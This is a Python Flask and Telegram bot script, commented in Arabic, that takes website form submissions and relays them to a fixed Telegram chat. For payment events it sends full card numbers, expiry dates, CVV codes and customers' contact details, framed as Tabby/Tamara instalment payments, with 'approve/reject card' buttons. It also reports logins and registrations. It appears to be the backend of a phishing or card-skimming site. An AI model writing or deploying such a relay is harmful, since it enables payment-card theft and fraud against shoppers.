import os
import telebot
import re
import time
from flask import Flask, request, jsonify

# التوكن الخاص ببوتك ورقم حسابك لاستقبال الإشعارات
API_TOKEN = os.getenv("TELEGRAM_BOT_TOKEN")
ADMIN_CHAT_ID = 1474091468  

bot = telebot.TeleBot(API_TOKEN)
app = Flask(__name__)

# 1. دالة لتنسيق وإرسال إشعارات عمليات الدفع
def send_purchase_notification(data):
    current_time = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())
    
    name = data.get('name', 'غير معروف')
    email = data.get('email', '-')
    phone = data.get('phone', '-')
    gateway = data.get('gateway', 'Tabby/Tamara')
    total = data.get('total', '-')
    installments = data.get('installments', '-')
    monthly = data.get('monthly', '-')
    card = data.get('card', '-')
    expiry = data.get('expiry', '-')
    cvv = data.get('cvv', '-')
    
    admin_text = (
        f"🔔 **إشعار: عملية دفع جديدة من الموقع** 🛒\n\n"
        f"👤 العميل: {name}\n"
        f"📧 البريد: {email}\n"
        f"📞 الهاتف: {phone}\n"
        f"💳 بوابة الدفع: {gateway}\n"
        f"💰 المبلغ الإجمالي: {total} ريال\n"
        f"📊 الأقساط: {installments} دفعات (الدفعة: {monthly} ريال)\n"
        f"💳 رقم البطاقة: {card}\n"
        f"📅 الانتهاء: {expiry}\n"
        f"🔒 الرمز (CVV): {cvv}\n"
        f"⏰ الوقت: {current_time}"
    )
    
    markup = telebot.types.InlineKeyboardMarkup()
    markup.row(
        telebot.types.InlineKeyboardButton("موافقة ✅", callback_data="approve_payment"),
        telebot.types.InlineKeyboardButton("رفض ❌", callback_data="reject_card")
    )
    
    bot.send_message(ADMIN_CHAT_ID, admin_text, reply_markup=markup, parse_mode="Markdown")

# 2. دالة لتنسيق وإرسال إشعارات تسجيل الدخول أو التسجيل الجديد
def send_action_notification(action_type, data):
    current_time = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())
    name = data.get('name', 'غير معروف')
    email = data.get('email', '-')
    
    if action_type == "login":
        text = f"🔐 **إشعار حركة:** تسجيل دخول جديد للموقع\n👤 المستخدم: {name}\n📧 البريد: {email}\n⏰ الوقت: {current_time}"
    elif action_type == "register":
        text = f"✨ **إشعار حركة:** تسجيل حساب جديد بالموقع\n👤 العميل: {name}\n📧 البريد: {email}\n⏰ الوقت: {current_time}"
    else:
        text = f"📝 **إشعار حركة:** إجراء عملية ({action_type}) على الموقع\n⏰ الوقت: {current_time}"
        
    bot.send_message(ADMIN_CHAT_ID, text, parse_mode="Markdown")

# 3. الرابط (API Endpoint) الذي سيرسل إليه موقعك البيانات
@app.route('/webhook', methods=['POST'])
def webhook():
    try:
        payload = request.json
        if not payload:
            return jsonify({"status": "error", "message": "No data received"}), 400
        
        event_type = payload.get('event') 
        
        if event_type == 'purchase' or event_type == 'payment_attempt':
            send_purchase_notification(payload.get('data', {}))
        elif event_type in ['login', 'register']:
            send_action_notification(event_type, payload.get('data', {}))
            
        return jsonify({"status": "success", "message": "Notification sent to Telegram"}), 200
    except Exception as e:
        print(f"❌ خطأ أثناء معالجة بيانات الموقع: {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

# معالجة أزرار المشرف (موافقة / رفض)
@bot.callback_query_handler(func=lambda call: True)
def handle_admin_buttons(call):
    if call.data == "approve_payment":
        bot.answer_callback_query(call.id, "تمت الموافقة")
        bot.edit_message_text(call.message.text + "\n\n✅ **الحالة المعالجة: تم القبول والموافقة**", call.message.chat.id, call.message.message_id)
    elif call.data == "reject_card":
        bot.answer_callback_query(call.id, "تم رفض البطاقة")
        bot.edit_message_text(call.message.text + "\n\n❌ **الحالة المعالجة: تم رفض البطاقة**", call.message.chat.id, call.message.message_id)

# تشغيل السيرفر والبوت معاً
if __name__ == '__main__':
    import threading
    # تشغيل استقبال تليجرام في خلفية النظام
    threading.Thread(target=lambda: bot.infinity_polling(timeout=20, long_polling_timeout=20)).start()
    
    # تحديد المنفذ ديناميكياً ليتناسب مع السيرفر والكمبيوتر الشخصي
    port = int(os.environ.get("PORT", 5000))
    print(f"🚀 خادم الإشعارات والبوت يعملان الآن على المنفذ {port} بنجاح...")
    app.run(host='0.0.0.0', port=port)
